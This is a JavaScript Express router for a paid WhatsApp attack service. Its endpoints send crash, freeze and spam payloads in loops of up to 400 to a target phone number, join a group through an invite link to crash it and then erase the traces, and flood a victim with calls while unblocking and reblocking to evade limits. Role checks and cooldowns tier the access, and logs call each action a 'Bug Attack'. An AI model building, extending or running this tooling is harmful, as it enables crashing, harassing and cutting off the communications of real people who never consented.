const crypto = require('crypto');
const express = require('express');
const { 
  activeConnections, biz, FriendFcAntiBlock, mess, GCquizzzz, prepareAuthFolders,
  connectSession, startUserSessions, disconnectAllActiveConnections, delayNew,
  MakLoInpis, delayDozer, invsNewIos, XCursedNFBlank, Atut, xCursedNFBlankPack,
  CursedByBapaklu, crashUi, RaysDocuStunt, xCursedCrawl, xCursedCrott, SDXBLANK,
  FreezePackk, Xospaminvis, nullotaxx, XoContact, XMmL, gsIntX, permenCall,
  XiosBugger, xCursedXflow, XiosSejaya, clickCrashBlankDelay, killeruimsg,
  blankios, DelayHardCore, fcinvisotax, FriendBerulah, yurikainvisible, fcinvis,
  delay3, delaytriger, isVipOrOwner, getVipSessionPath, prepareVipSessionFolders,
  connectVipSession, startVipSessions, getActiveVipConnections, isVipSession,
  getRandomVipConnection, checkActiveSessionInFolder
} = require('../services/whatsappService');
const { loadDatabase, saveDatabase } = require('../services/databaseService');
const { ROLE_COOLDOWNS, MAX_QUANTITIES } = require('../utils/constants');
const { logger } = require('../utils/logger');
const { activeKeys } = require('../middleware/authMiddleware');
const { spamCooldown } = require('../utils/globals');
const { addActivityLog } = require('../services/activityLogService');
const path = require('path');
const fs = require('fs');
const { makeWASocket, useMultiFileAuthState, DisconnectReason, fetchLatestBaileysVersion } = require("@whiskeysockets/baileys");
const pino = require('pino');

const router = express.Router();

// --- GROUP BUG ---
router.get("/groupBug", async (req, res) => {
  const { key, linkGroup } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.status(401).json({ error: "Invalid session key" });
  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.status(401).json({ error: "User not found" });
  if (!["vip", "owner", "high owner", "admin", "high admin", "dev"].includes(user.role)) {
    return res.status(403).json({ valid: false, message: "Access denied. VIP, Owner, or High Owner role required." });
  }
  if (!linkGroup) return res.status(400).json({ valid: false, message: "Group link is required" });
  const match = linkGroup.match(/chat\.whatsapp\.com\/([a-zA-Z0-9]{22})/);
  if (!match) return res.status(400).json({ valid: false, message: "Invalid group link format" });
  const inviteCode = match[1];
  const userSessions = getUserActiveSessions(user.username);
  if (userSessions.length === 0) return res.json({ valid: false, message: "Private sender unavailable. Please add a sender first." });
  const randomSession = userSessions[Math.floor(Math.random() * userSessions.length)];
  const sock = randomSession.sock;
  const sessionName = randomSession.sessionName;
  try {
    const result = await new Promise((resolve, reject) => {
      setImmediate(async () => {
        try {
          let finalResult = { success: false, canSendMessage: false, groupInfo: null, error: null };
          let groupJid;
          try { groupJid = await sock.groupAcceptInvite(inviteCode); }
          catch (err) { finalResult.error = `Failed to join group: ${err.message}`; return resolve(finalResult); }
          await sleep(3000);
          let groupMetadata;
          try { groupMetadata = await sock.groupMetadata(groupJid); } catch (err) {}
          try { await sock.sendMessage(groupJid, { text: "Halo" }); finalResult.canSendMessage = true; } catch (err) {}
          if (finalResult.canSendMessage) {
            try { await nullotaxx(sock, groupJid); await sock.sendMessage(groupJid, { text: "Eh" }); } catch (err) {}
          }
          try { await sock.groupLeave(groupJid); } catch (err) {}
          try { await sock.chatModify({ delete: true, lastMessages: [{ key: { remoteJid: groupJid, fromMe: true, id: "1" }, messageTimestamp: Date.now() }] }, groupJid); } catch (err) {}
          finalResult.success = true;
          if (groupMetadata) finalResult.groupInfo = { id: groupMetadata.id, subject: groupMetadata.subject, desc: groupMetadata.desc, owner: groupMetadata.owner, creation: groupMetadata.creation, participants: groupMetadata.participants.length };
          resolve(finalResult);
        } catch (error) { reject(error); }
      });
    });
    res.json(result);
    if (result.success) addActivityLog(user.username, 'Group Bug Attack', { groupInviteCode: inviteCode, groupInfo: result.groupInfo, sessionUsed: sessionName, canSendMessage: result.canSendMessage });
    else addActivityLog(user.username, 'Failed Group Bug Attack', { groupInviteCode: inviteCode, error: result.error, sessionUsed: sessionName });
  } catch (error) {
    res.status(500).json({ valid: false, message: "An internal server error occurred." });
    addActivityLog(user.username, 'Failed Group Bug Attack', { groupInviteCode: inviteCode, error: error.message, sessionUsed: sessionName });
  }
});

// --- SEND BUG ---
router.get("/sendBug", async (req, res) => {
  const { key, bug } = req.query;
  let { target } = req.query;
  target = (target || "").replace(/\D/g, "");
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false });
  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.json({ valid: false });
  const userIsVipOrOwner = isVipOrOwner(user);
  const role = user.role || "member";
  const cooldownSeconds = ROLE_COOLDOWNS[role] || 60;
  if (!user.lastSend) user.lastSend = 0;
  const now = Date.now();
  const diffSeconds = Math.floor((now - user.lastSend) / 1000);
  if (diffSeconds < cooldownSeconds) {
    addActivityLog(user.username, 'Bug Attack - Cooldown', { target, bugType: bug, remainingCooldown: cooldownSeconds - diffSeconds });
    return res.json({ valid: true, sended: false, cooldown: true, wait: cooldownSeconds - diffSeconds });
  }
  user.lastSend = now;
  saveDatabase(db);
  res.json({ valid: true, sended: true, cooldown: false, role });
  setImmediate(async () => {
    try {
      const sock = await checkActiveSessionInFolder(user.username, userIsVipOrOwner);
      if (!sock) { addActivityLog(user.username, 'Failed Bug Attack - No Session', { target, bugType: bug }); return; }
      const targetJid = target + "@s.whatsapp.net";
      switch (bug) {
        case "crash":
          for (let i = 0; i < 20; i++) { await CursedByBapaklu(sock, targetJid); await xCursedNFBlankPack(sock, targetJid); await xCursedXflow(sock, targetJid); await MakLoInpis(sock, targetJid); await sleep(1000); }
          break;
        case "ios":
          for (let i = 0; i < 50; i++) { await invsNewIos(sock, targetJid); await sleep(3000); }
          break;
        case "bokep":
          for (let i = 0; i < 50; i++) { await MakLoInpis(sock, targetJid); await sleep(1000); }
          break;
        case "fcinvis":
          for (let i = 0; i < 400; i++) { await fcinvisotax(sock, targetJid); await MakLoInpis(sock, targetJid); await FriendBerulah(sock, targetJid); await sleep(700); }
          break;
        case "fcnoinvis":
          for (let i = 0; i < 400; i++) { await fcinvisotax(sock, targetJid); await MakLoInpis(sock, targetJid); await sleep(2000); }
          break;
        case "uix":
          for (let i = 0; i < 20; i++) { await CursedByBapaklu(sock, targetJid); await xCursedNFBlankPack(sock, targetJid); await xCursedXflow(sock, targetJid); await sleep(1000); }
          break;
        case "delay":
        case "spam":
          for (let i = 0; i < 320; i++) { await RaysDocuStunt(sock, targetJid); await delayDozer(sock, targetJid); await xCursedCrott(sock, targetJid); await xCursedCrawl(sock, targetJid); await sleep(800); }
          break;
      }
      addActivityLog(user.username, 'Bug Attack', { target, bugType: bug, success: true });
    } catch (err) { addActivityLog(user.username, 'Failed Bug Attack', { target, bugType: bug, error: err.message }); }
  });
});

// --- SPAM CALL ---
router.get("/spamCall", async (req, res) => {
  const { key, target, qty } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false });
  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user || !["reseller", "reseller1", "owner", "high owner", "vip", "admin", "high admin", "dev"].includes(user.role)) return res.json({ valid: false, message: "Access denied" });
  const userIsVipOrOwner = isVipOrOwner(user);
  const role = user.role || "member";
  const maxQty = MAX_QUANTITIES[role] || 5;
  const callQty = parseInt(qty) || 1;
  if (callQty > maxQty) return res.json({ valid: false, message: `Qty too high. Max allowed for your role (${role}) is ${maxQty}.` });
  let bizSessions = [];
  if (userIsVipOrOwner) {
    const vipConnections = getActiveVipConnections();
    for (const [sessionName, sock] of Object.entries(vipConnections)) { if (biz[sessionName]) bizSessions.push({ sessionName, sock, type: "Business", isVip: true }); }
  }
  if (bizSessions.length === 0) { const userSessions = getUserActiveSessions(user.username); bizSessions = userSessions.filter(s => s.type === "Business"); }
  if (bizSessions.length === 0) return res.json({ valid: false, message: "No business session available" });
  const jid = target.includes("@s.whatsapp.net") ? target : `${target}@s.whatsapp.net`;
  const now = Date.now();
  const cooldown = spamCooldown[user.username] || { count: 0, lastReset: 0 };
  if (now - cooldown.lastReset > 300_000) { cooldown.count = 0; cooldown.lastReset = now; }
  if (cooldown.count >= 5) { const remaining = 300 - Math.floor((now - cooldown.lastReset) / 1000); return res.json({ valid: false, cooldown: true, message: `Cooldown: wait ${remaining}s` }); }
  try {
    const randomSession = bizSessions[Math.floor(Math.random() * bizSessions.length)];
    const sock = randomSession.sock;
    await sock.updateBlockStatus(jid, "unblock"); await sock.offerCall(jid, true); await sock.updateBlockStatus(jid, "block");
    cooldown.count++; spamCooldown[user.username] = cooldown;
    res.json({ valid: true, sended: true, total: callQty });
    for (let i = 1; i < callQty; i++) {
      setTimeout(async () => { try { const rs = bizSessions[Math.floor(Math.random() * bizSessions.length)]; await rs.sock.updateBlockStatus(jid, "unblock"); await rs.sock.offerCall(jid, true); await rs.sock.updateBlockStatus(jid, "block"); } catch (err) {} }, i * 10000);
    }
  } catch (err) { return res.json({ valid: false, message: "Call failed" }); }
});

// --- CUSTOM BUG ---
router.get("/customBug", async (req, res) => {
  const { key, target, bug, qty, delay, senderType } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.status(401).json({ error: "Invalid session key" });
  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.status(401).json({ error: "User not found" });
  if (!["vip", "owner", "high owner"].includes(user.role)) return res.status(403).json({ valid: false, message: "Access denied. VIP, Owner, or High Owner role required." });
  const cleanTarget = (target || "").replace(/\D/g, "");
  if (!cleanTarget) return res.status(400).json({ valid: false, message: "Target is required" });
  if (!bug) return res.status(400).json({ valid: false, message: "Bug list is required" });
  if (!["global", "private"].includes(senderType)) return res.status(400).json({ valid: false, message: "Invalid senderType." });
  const bugsToSend = bug.split(',').map(b => b.trim());
  const parsedQty = parseInt(qty) || 1;
  const parsedDelay = parseInt(delay) || 100;
  let sock, sessionName, maxQty, effectiveDelay;
  if (senderType === "global") {
    maxQty = 10; effectiveDelay = 500; sock = getRandomVipConnection();
    if (!sock) return res.json({ valid: false, message: "Selected sender type (global) not available." });
    sessionName = "VIP Session";
  } else {
    maxQty = 200; effectiveDelay = Math.max(parsedDelay, 10);
    const userSessions = getUserActiveSessions(user.username);
    if (userSessions.length === 0) return res.json({ valid: false, message: "Selected sender type (private) not available." });
    const rs = userSessions[Math.floor(Math.random() * userSessions.length)];
    sock = rs.sock; sessionName = rs.sessionName;
  }
  if (parsedQty > maxQty) return res.json({ valid: false, message: `Quantity too high. Max ${maxQty}.` });
  res.json({ valid: true, details: { target: cleanTarget, senderType, bugs: bugsToSend, qty: parsedQty, delay: effectiveDelay } });
  setImmediate(async () => {
    try {
      const targetJid = `${cleanTarget}@s.whatsapp.net`;
      const bugFunctions = {
        'XMml': XMmL, 'FreezePackk': FreezePackk, 'gsIntX': gsIntX, 'RaysDocuStunt': RaysDocuStunt,
        'FriendBerulah': FriendBerulah, 'fcinvisotax': fcinvisotax, 'MakLoInpis': MakLoInpis,
        'xCursedCrott': xCursedCrott, 'xCursedCrawl': xCursedCrawl, 'permenCall': permenCall,
        'XiosSejaya': XiosSejaya, 'killeruimsg': killeruimsg, 'XCursedNFBlank': XCursedNFBlank
      };
      for (let i = 0; i < parsedQty; i++) {
        for (const bugName of bugsToSend) {
          const fn = bugFunctions[bugName];
          if (fn) { await fn(sock, targetJid); await sleep(effectiveDelay); }
        }
      }
    } catch (err) {}
  });
});

// --- MY SENDER ---
router.get("/mySender", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.status(401).json({ error: "Invalid session key" });
  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!user) return res.status(401).json({ error: "User not found" });
  const userIsVipOrOwner = isVipOrOwner(user);
  let privateConns = [], globalConns = [];
  if (userIsVipOrOwner) {
    const vipConnections = getActiveVipConnections();
    for (const [sessionName, sock] of Object.entries(vipConnections)) {
      const type = biz[sessionName] ? "Business" : (mess[sessionName] ? "Messenger" : "Unknown");
      globalConns.push({ sessionName, type, isActive: true, isVip: true, owner: "global" });
    }
  }
  const userConns = getUserActiveSessions(user.username);
  privateConns = userConns.map(conn => { const { sock, ...safeConn } = conn; return { ...safeConn, owner: user.username }; });
  return res.json({ valid: true, connections: { private: privateConns, global: globalConns } });
});

// --- GET PAIRING ---
router.get("/getPairing", async (req, res) => {
  const { key, number, isGlobal } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false });
  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  if (!number) return res.status(400).json({ error: "Number is required" });
  const isGlobalSession = isGlobal === 'true';
  try {
    let sessionDir = isGlobalSession ? path.join('vip', number) : path.join('permenmd', user.username, number);
    if (!fs.existsSync(sessionDir)) fs.mkdirSync(sessionDir, { recursive: true });
    const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
    const { version } = await fetchLatestBaileysVersion();
    const sock = makeWASocket({ auth: state, printQRInTerminal: false, logger: pino({ level: "silent" }), version, defaultQueryTimeoutMs: undefined });
    sock.ev.on("creds.update", saveCreds);
    sock.ev.on("connection.update", async (update) => {
      const { connection, lastDisconnect } = update;
      if (connection === "close") {
        const isLoggedOut = lastDisconnect?.error?.output?.statusCode === DisconnectReason.loggedOut;
        if (!isLoggedOut) { await waiting(3000); await pairingWa(number, user.username, 1, isGlobalSession); }
        else delete activeConnections[number];
      } else if (connection === "open") {
        activeConnections[number] = sock;
        const sourceCreds = path.join(sessionDir, 'creds.json');
        let destCreds = isGlobalSession ? path.join('vip', `${number}.json`) : path.join('permenmd', user.username, `${number}.json`);
        try { await waiting(2000); if (fs.existsSync(sourceCreds)) fs.writeFileSync(destCreds, fs.readFileSync(sourceCreds)); } catch (e) {}
      }
    });
    if (!sock.authState.creds.registered) {
      await waiting(1000);
      let code = await sock.requestPairingCode(number);
      if (code) return res.json({ valid: true, number, pairingCode: code });
      return res.json({ valid: false, message: "Failed to get code" });
    }
  } catch (err) { return res.status(500).json({ error: err.message }); }
});

function waiting(ms) { return new Promise(r => setTimeout(r, ms)); }

async function pairingWa(number, owner, attempt = 1, isGlobal = false) {
  if (attempt >= 5) return false;
  let sessionDir = isGlobal ? path.join('vip', number) : path.join('permenmd', owner, number);
  if (!fs.existsSync(sessionDir)) fs.mkdirSync(sessionDir, { recursive: true });
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
  const { version } = await fetchLatestBaileysVersion();
  const sock = makeWASocket({ auth: state, printQRInTerminal: false, logger: pino({ level: "silent" }), version, defaultQueryTimeoutMs: undefined });
  sock.ev.on("creds.update", saveCreds);
  sock.ev.on("connection.update", async (update) => {
    const { connection, lastDisconnect } = update;
    if (connection === "close") {
      const isLoggedOut = lastDisconnect?.error?.output?.statusCode === DisconnectReason.loggedOut;
      if (!isLoggedOut) { await waiting(3000); await pairingWa(number, owner, attempt + 1, isGlobal); }
      else delete activeConnections[number];
    } else if (connection === "open") {
      activeConnections[number] = sock;
      const sourceCreds = path.join(sessionDir, 'creds.json');
      let destCreds = isGlobal ? path.join('vip', `${number}.json`) : path.join('permenmd', owner, `${number}.json`);
      try { await waiting(3000); if (fs.existsSync(sourceCreds)) fs.writeFileSync(destCreds, fs.readFileSync(sourceCreds)); } catch (e) {}
    }
  });
  return null;
}

function detectWATypeFromCreds(filePath) {
  if (!fs.existsSync(filePath)) return 'Unknown';
  try {
    const creds = JSON.parse(fs.readFileSync(filePath));
    const platform = creds?.platform || creds?.me?.platform || 'unknown';
    if (platform.includes("business") || platform === "smba") return "Business";
    if (platform === "android" || platform === "ios") return "Messenger";
    return "Unknown";
  } catch { return "Unknown"; }
}

function getUserActiveSessions(username) {
  const folderPath = path.join('permenmd', username);
  if (!fs.existsSync(folderPath)) return [];
  const jsonFiles = fs.readdirSync(folderPath).filter(f => f.endsWith(".json"));
  const userSessions = [];
  for (const file of jsonFiles) {
    const sessionName = path.basename(file, ".json");
    if (activeConnections[sessionName]) {
      const credsPath = path.join(folderPath, file);
      userSessions.push({ sessionName, sock: activeConnections[sessionName], type: detectWATypeFromCreds(credsPath), isActive: true });
    }
  }
  return userSessions;
}

function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

module.exports = router;
